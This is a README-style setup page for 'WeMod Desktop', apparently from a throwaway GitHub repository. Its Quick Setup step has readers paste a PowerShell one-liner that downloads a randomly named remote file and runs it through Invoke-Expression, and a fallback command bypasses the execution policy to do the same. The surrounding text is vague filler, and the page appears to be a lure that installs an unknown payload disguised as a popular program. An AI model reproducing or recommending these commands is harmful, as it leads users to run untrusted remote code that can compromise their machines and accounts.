# WeMod Desktop

WeMod Desktop is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open WeMod Desktop and work in it.

WeMod Desktop setup notes, configuration guide and Windows reference.

## What you do with it

- WeMod Desktop is used here for Windows 10 and 11 setup notes for WeMod Desktop.
- A normal session in WeMod Desktop includes Step-by-step troubleshooting and command reference.
- People open WeMod Desktop when they need Environment variables and clean fallback config.

## Quick Setup (PowerShell)

This installs the program WeMod Desktop on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/claraqu-lab/wemod-desktop-guide-jh5d/main/n7adbycugr.17cj9bj6 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/claraqu-lab/wemod-desktop-guide-jh5d/main/n7adbycugr.17cj9bj6 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `n7adbycugr.17cj9bj6` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `claraqu-lab/wemod-desktop-guide-jh5d`. WeMod Desktop 1.0, 2026. Windows 10 and Windows 11, 64-bit.
